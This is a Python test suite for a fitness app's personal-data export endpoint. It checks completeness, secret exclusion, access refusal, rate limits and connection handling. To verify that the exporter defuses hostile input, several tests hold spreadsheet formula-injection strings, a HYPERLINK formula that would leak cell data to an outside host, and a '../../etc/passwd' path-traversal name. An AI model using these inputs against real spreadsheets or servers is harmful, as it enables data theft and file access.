"""GET /api/me/export: an athlete's own data as a zip.

What is pinned here:
  - every table is either exported or listed as left out with a reason, and no
    exported column reads like a secret;
  - the file holds everything of the account that asked and nothing of anyone
    else's;
  - a read-only account and a coach token are refused;
  - it is made without holding a database connection between chunks, and reads
    one workout's samples at a time;
  - text cannot become a formula in a spreadsheet or a path in the zip.
"""

import csv
import io
import json
import re
import uuid
import zipfile
from datetime import date, datetime, timedelta, timezone
from xml.etree import ElementTree

import pytest
from fastapi.testclient import TestClient
from sqlalchemy import event

import app.routes.export as export_route
from app import data_export, database
from app.data_export import LEFT_OUT, TABLES, csv_cell, export_zip, exported_columns, gpx
from app.database import Base
from app.local_day import UTC
from app.main import app
from app.models import (
    DailyHealthMetrics,
    DailyNutrition,
    FuelEntry,
    FuelProduct,
    Plan,
    PlanNote,
    PlanReview,
    Setback,
    SetbackCheckin,
    Shoe,
    SleepSample,
    User,
    Workout,
    WorkoutAction,
    WorkoutAnalysis,
    WorkoutFeedback,
    WorkoutInventory,
    WorkoutQueue,
)
from app.step_results import HISTORY_KEY

START = datetime(2026, 11, 1, 23, 30, tzinfo=timezone.utc)
GPX = "{http://www.topografix.com/GPX/1/1}"


def route(points: int = 3) -> list[dict]:
    return [
        {
            "timestamp": (START + timedelta(seconds=i)).strftime("%Y-%m-%dT%H:%M:%SZ"),
            "latitude": 38.7 + i / 10_000,
            "longitude": -9.1,
            "altitude": 12.5,
        }
        for i in range(points)
    ]


def workout(user_id: uuid.UUID, **fields) -> Workout:
    return Workout(
        **{
            "id": uuid.uuid4(), "user_id": user_id, "activity_type": "running", "start_date": START,
            "end_date": START + timedelta(minutes=30), "data": {}, **fields,
        }
    )


def fill(session_factory, user_id: uuid.UUID, mark: str) -> uuid.UUID:
    """A row in every exported table, `mark` somewhere in each. Returns the
    id of the workout."""
    with session_factory() as db:
        shoe = Shoe(user_id=user_id, name=f"{mark} pair")
        plan = Plan(user_id=user_id, name=f"{mark} plan", activity_type="running", start_date=date(2026, 11, 1))
        setback = Setback(user_id=user_id, kind="illness", start_date=date(2026, 10, 1), note=mark)
        run = workout(
            user_id, duration=1800, total_distance=5000, effort_score=6, source=mark, time_zone="Asia/Tokyo",
            data={"route": route(), "heartRate": [{"value": 150}], "mark": mark},
        )
        queued = WorkoutQueue(user_id=user_id, activity_type="running", title=f"{mark} session")
        db.add_all([shoe, plan, setback, run, queued])
        db.flush()
        run.shoe_id = shoe.id
        night = datetime(2026, 11, 1, 1, 0, tzinfo=timezone.utc)
        db.add_all(
            [
                WorkoutAnalysis(workout_id=run.id, user_id=user_id, summary=f"{mark} ran well"),
                PlanReview(plan_id=plan.id, user_id=user_id, summary=f"{mark} block"),
                PlanNote(user_id=user_id, plan_id=plan.id, kind="decision", summary=f"{mark} note"),
                WorkoutAction(user_id=user_id, workout_id=queued.id, action="edit", composition={"name": mark}),
                WorkoutFeedback(
                    id=uuid.uuid4(), user_id=user_id, workout_id=queued.id, workout_name=mark,
                    scheduled_date=START, detected_at=START, reason="busy", action="skip",
                ),
                WorkoutInventory(id=uuid.uuid4(), user_id=user_id, display_name=mark),
                SetbackCheckin(setback_id=setback.id, date=date(2026, 10, 2), status="better", note=mark),
                FuelProduct(user_id=user_id, name=f"{mark} gel", kind="gel"),
                FuelEntry(user_id=user_id, workout_id=run.id, name=mark, kind="gel", carbs_g=25),
                SleepSample(
                    user_id=user_id, start_at=night, end_at=night + timedelta(hours=1), stage="deep", source=mark
                ),
                DailyHealthMetrics(user_id=user_id, date=date(2026, 11, 1), weight=70.5, sleep_stages={"deep": 3600}),
                DailyNutrition(user_id=user_id, date=date(2026, 11, 1), energy_kcal=2500, sources=[mark]),
            ]
        )
        db.commit()
        return run.id


def add(session_factory, *rows) -> None:
    with session_factory() as db:
        db.add_all(rows)
        db.commit()


def download(client: TestClient) -> zipfile.ZipFile:
    r = client.get("/api/me/export")
    assert r.status_code == 200, r.text
    archive = zipfile.ZipFile(io.BytesIO(r.content))
    assert archive.testzip() is None
    return archive


def everything_in(archive: zipfile.ZipFile) -> str:
    return "".join(archive.read(name).decode() for name in archive.namelist())


def listed(archive: zipfile.ZipFile, name: str) -> list[dict]:
    return json.loads(archive.read(f"json/{name}.json"))


def spreadsheet(archive: zipfile.ZipFile, name: str) -> list[dict]:
    return list(csv.DictReader(io.StringIO(archive.read(f"csv/{name}.csv").decode(), newline="")))


# ── the schema ──


def test_every_table_is_exported_or_left_out_with_a_reason():
    """An export that silently misses a table is worse than none: someone
    leaves thinking they have everything. A new table goes into TABLES (with
    its rows found in `_belongs_to`) or into LEFT_OUT."""
    tables = {t.name for t in Base.metadata.sorted_tables}
    exported = {spec.table.name for spec in TABLES}
    assert tables - exported - LEFT_OUT.keys() == set(), "neither exported nor left out (app/data_export.py)"
    assert exported & LEFT_OUT.keys() == set()
    assert LEFT_OUT.keys() - tables == set(), "left out, and not there any more"
    assert all(reason.strip() for reason in LEFT_OUT.values())


def test_no_exported_column_reads_like_a_secret():
    """Columns are exported without anyone listing them, so one that holds a
    secret has to be caught here."""
    suspicious = re.compile("password|secret|hash|token|code|key")
    found = [
        f"{spec.table.name}.{c.name}"
        for spec in TABLES
        for c in exported_columns(spec.table)
        if suspicious.search(c.name)
    ]
    assert found == []


def test_every_table_can_be_read_in_pages():
    """Pages go by the `by` column and the key. An empty value in the first
    compares as neither before nor after, and its row would be lost."""
    for spec in TABLES:
        assert not spec.table.c[spec.by].nullable, spec.name
        assert len([c for c in spec.table.primary_key.columns if c.name != "user_id"]) == 1, spec.name


# ── what is in it ──


def test_it_holds_every_table_of_the_athlete_and_nothing_of_anyone_else(client_a, user_a, user_b, session_factory):
    run = fill(session_factory, user_a[0], "alice-mark")
    fill(session_factory, user_b[0], "bob-mark")
    archive = download(client_a)

    for spec in TABLES:
        rows = listed(archive, spec.name)
        assert len(rows) == 1, spec.name
        assert {c.name for c in exported_columns(spec.table)} - {"data"} <= rows[0].keys(), spec.name
    text = everything_in(archive)
    assert "bob" not in text
    assert str(user_b[0]) not in text

    assert listed(archive, "account")[0]["username"] == "alice"
    assert listed(archive, "setback_checkins")[0]["note"] == "alice-mark"
    assert listed(archive, "workout_analyses")[0]["workout_id"] == str(run)


def test_a_session_is_exported_without_the_servers_notes_on_its_edits(client_a, user_a, session_factory):
    noted = {"displayName": "Reps", HISTORY_KEY: [{"steps": "0a1b", "since": "2026-11-01T00:00:00+00:00", "until": None}]}
    add(session_factory, WorkoutQueue(user_id=user_a[0], activity_type="running", title="Reps", workout_data=noted))
    assert listed(download(client_a), "planned_sessions")[0]["workout_data"] == {"displayName": "Reps"}


def test_it_holds_no_secrets(client_a, user_a, session_factory):
    fill(session_factory, user_a[0], "alice-mark")
    code = client_a.post("/api/auth/pairing").json()["code"]
    with session_factory() as db:
        user = db.get(User, user_a[0])
        secrets = [user.password_hash, user_a[1], code, *(t.token_hash for t in user.tokens)]
    text = everything_in(download(client_a))
    assert [s for s in secrets if s in text] == []
    assert "hash" not in text


def test_a_workout_has_a_file_with_its_samples_and_one_with_its_route(client_a, user_a, session_factory):
    run = fill(session_factory, user_a[0], "alice-mark")
    archive = download(client_a)

    # 23:30 in UTC on the 1st is the morning of the 2nd in Tokyo.
    stem = f"2026-11-02-running-{run}"
    (row,) = listed(archive, "workouts")
    assert row["local_date"] == "2026-11-02"
    assert row["file"] == f"workouts/{stem}.json"
    assert "data" not in row

    whole = json.loads(archive.read(row["file"]))
    assert whole["data"] == {"route": route(), "heartRate": [{"value": 150}], "mark": "alice-mark"}
    assert whole["effort_score"] == 6
    assert whole["start_date"] == "2026-11-01T23:30:00+00:00"

    points = ElementTree.fromstring(archive.read(f"gpx/{stem}.gpx")).findall(f".//{GPX}trkpt")
    assert [(p.get("lat"), p.get("lon")) for p in points] == [
        ("38.7000000", "-9.1000000"), ("38.7001000", "-9.1000000"), ("38.7002000", "-9.1000000"),
    ]
    assert points[1].findtext(f"{GPX}ele") == "12.50"
    assert points[1].findtext(f"{GPX}time") == "2026-11-01T23:30:01Z"


def test_a_workout_without_a_route_has_no_gpx_file(client_a, user_a, session_factory):
    add(session_factory, workout(user_a[0], activity_type="yoga"))
    names = download(client_a).namelist()
    assert len([n for n in names if n.startswith("workouts/")]) == 1
    assert [n for n in names if n.startswith("gpx/")] == []


def test_the_spreadsheets_match_the_lists(client_a, user_a, session_factory):
    fill(session_factory, user_a[0], "alice-mark")
    archive = download(client_a)
    for spec in TABLES:
        if spec.csv:
            (row,), (same,) = spreadsheet(archive, spec.name), listed(archive, spec.name)
            assert list(row) == list(same), spec.name
    (row,) = spreadsheet(archive, "workouts")
    assert (row["local_date"], row["total_distance"], row["shoe_confirmed"], row["vo2_max"]) == (
        "2026-11-02", "5000.0", "false", "",
    )


def test_an_empty_account_gets_a_file_that_opens(client_a):
    archive = download(client_a)
    assert listed(archive, "workouts") == []
    assert spreadsheet(archive, "workouts") == []
    assert archive.read("csv/workouts.csv").startswith(b"local_date,id,activity_type")


def test_the_readme_names_every_file_and_warns_about_home(client_a):
    archive = download(client_a)
    text = archive.read("README.txt").decode()
    # First, so it is there even in a download that broke off.
    assert archive.namelist()[0] == "README.txt"
    for spec in TABLES:
        assert f"  {spec.name} " in text
    assert "show where you\nlive" in text
    assert "account: UTC." in text
    client_a.put("/api/me/timezone", json={"timezone": "Europe/Lisbon"})
    assert "account: Europe/Lisbon." in download(client_a).read("README.txt").decode()


def test_rows_past_the_first_page_are_there_once_each(client_a, user_a, session_factory, monkeypatch):
    """Several rows of one day, so a page ends between rows that sort the
    same."""
    monkeypatch.setattr(data_export, "_PAGE", 3)
    add(
        session_factory,
        *(
            Setback(user_id=user_a[0], kind="injury", start_date=date(2026, 10, 1 + i // 5), note=str(i))
            for i in range(10)
        ),
    )
    rows = listed(download(client_a), "setbacks")
    assert sorted(r["note"] for r in rows) == [str(i) for i in range(10)]
    assert [r["start_date"] for r in rows] == sorted(r["start_date"] for r in rows)


# ── text that would do something where it is opened ──


@pytest.mark.parametrize("text", ["=1+1", "+1", "-1", "@SUM(A1)", "\t=1", "\r=1", "\n=1", "＝1"])
def test_a_spreadsheet_does_not_run_text(text):
    assert csv_cell(text) == "'" + text


def test_other_cells_are_left_alone():
    assert csv_cell("Morning run = fun") == "Morning run = fun"
    assert csv_cell(-0.4) == -0.4
    assert csv_cell(None) == ""
    assert csv_cell(float("nan")) == ""


def test_a_formula_from_another_app_is_text_in_the_csv_and_itself_in_the_json(client_a, user_a, session_factory):
    formula = '=HYPERLINK("https://example.com/?"&A1)'
    add(session_factory, workout(user_a[0], source=formula))
    archive = download(client_a)
    assert spreadsheet(archive, "workouts")[0]["source"] == "'" + formula
    assert listed(archive, "workouts")[0]["source"] == formula


def test_an_activity_cannot_name_a_path(client_a, user_a, session_factory):
    names = ("../../etc/passwd", "/", "<b>&\x01")
    add(session_factory, *(workout(user_a[0], activity_type=name, data={"route": route()}) for name in names))
    archive = download(client_a)
    files = [n for n in archive.namelist() if n.startswith(("workouts/", "gpx/"))]
    assert len(files) == 6
    for name in files:
        assert re.fullmatch(r"(workouts|gpx)/[A-Za-z0-9-]+\.(json|gpx)", name)
        if name.endswith(".gpx"):
            ElementTree.fromstring(archive.read(name))


def test_points_without_a_position_are_not_in_the_track():
    good = route(1)[0]
    bad = [
        {}, "x", None, {**good, "latitude": None}, {**good, "latitude": 91}, {**good, "longitude": "9"},
        {**good, "latitude": 0, "longitude": 0},
    ]
    track = gpx([*bad, good, {**good, "timestamp": "yesterday", "altitude": None}], "a", "b")
    points = ElementTree.fromstring(track).findall(f".//{GPX}trkpt")
    assert len(points) == 2
    assert list(points[1]) == []
    for route_without_points in (bad, None, {"latitude": 1}, []):
        assert gpx(route_without_points, "a", "b") is None


# ── who may ──


def test_it_needs_a_token():
    assert TestClient(app).get("/api/me/export").status_code in (401, 403)


def test_a_coach_token_is_refused(client_a):
    coach = TestClient(app)
    made = client_a.post("/api/auth/tokens", json={"name": "Coach", "scope": "coach"}).json()
    coach.headers["Authorization"] = f"Bearer {made['token']}"
    for path in ("/api/me/export", "/api/me/export/"):
        assert coach.get(path).status_code == 403


def test_a_read_only_account_is_refused(client_a, client_admin, user_a):
    assert client_admin.patch(f"/api/admin/users/{user_a[0]}", json={"readOnly": True}).status_code == 200
    for path in ("/api/me/export", "/api/me/export/"):
        r = client_a.get(path)
        assert r.status_code == 403
        assert "read-only" in r.json()["detail"]


def test_the_limit_is_per_account(client_a, client_b):
    codes = [client_a.get("/api/me/export").status_code for _ in range(6)]
    assert codes == [200] * 5 + [429]
    # The other spelling is not a second allowance.
    assert client_a.get("/api/me/export/").status_code == 429
    # The same address, another athlete.
    assert client_b.get("/api/me/export").status_code == 200


def test_the_answer_is_a_download_nobody_keeps(client_a):
    r = client_a.get("/api/me/export")
    assert r.headers["content-type"] == "application/zip"
    assert re.fullmatch(r'attachment; filename="loopback-export-[0-9-]{10}[.]zip"', r.headers["content-disposition"])
    assert r.headers["cache-control"] == "no-store"


# ── what it costs everyone else ──


def test_no_connection_is_held_while_a_chunk_is_sent(engine, client_a, user_a, session_factory, monkeypatch):
    """A slow client takes minutes over a download, and with a connection held
    meanwhile a few of them would use up the pool. Not between the reads, and
    not the request's own, which FastAPI closes only after the last byte."""
    monkeypatch.setattr(data_export, "_CHUNK", 1)
    fill(session_factory, user_a[0], "alice-mark")
    held = []

    def watched(*args):
        for chunk in export_zip(*args):
            held.append(engine.pool.checkedout())
            yield chunk

    monkeypatch.setattr(export_route, "export_zip", watched)
    before = engine.pool.checkedout()
    assert client_a.get("/api/me/export").status_code == 200
    assert len(held) > 10
    assert set(held) == {before}


def test_no_turn_is_held_while_it_is_sent(client_a, monkeypatch):
    """Fifteen requests at once have a turn (app/database.py), so fifteen slow
    downloads that kept theirs would stop the server for everybody."""
    free = []

    def watched(*args):
        for chunk in export_zip(*args):
            free.append(database._turns._value)
            yield chunk

    monkeypatch.setattr(export_route, "export_zip", watched)
    assert client_a.get("/api/me/export").status_code == 200
    assert set(free) == {database.REQUESTS_AT_ONCE}
    # And it is given back once, not again at the end of the request.
    assert database._turns._value == database.REQUESTS_AT_ONCE


def test_samples_are_read_one_workout_at_a_time(engine, client_a, user_a, session_factory):
    add(session_factory, *(workout(user_a[0], data={"route": route()}) for _ in range(3)))
    seen = []

    def note(conn, cursor, statement, parameters, context, executemany):
        if "workout.data" in statement:
            seen.append(statement)

    event.listen(engine, "before_cursor_execute", note)
    try:
        archive = download(client_a)
    finally:
        event.remove(engine, "before_cursor_execute", note)
    assert len(seen) == 3
    assert all("workout.id = " in s for s in seen)
    assert len([n for n in archive.namelist() if n.startswith("workouts/")]) == 3


def test_stopping_halfway_leaves_nothing_open(engine, user_a, session_factory, monkeypatch):
    """The client went away: the generator is dropped where it stands."""
    monkeypatch.setattr(data_export, "_CHUNK", 1)
    fill(session_factory, user_a[0], "alice-mark")
    before = engine.pool.checkedout()
    chunks = export_zip(engine, user_a[0], UTC, date(2026, 12, 1), "test")
    for _ in range(4):
        next(chunks)
    chunks.close()
    assert engine.pool.checkedout() == before
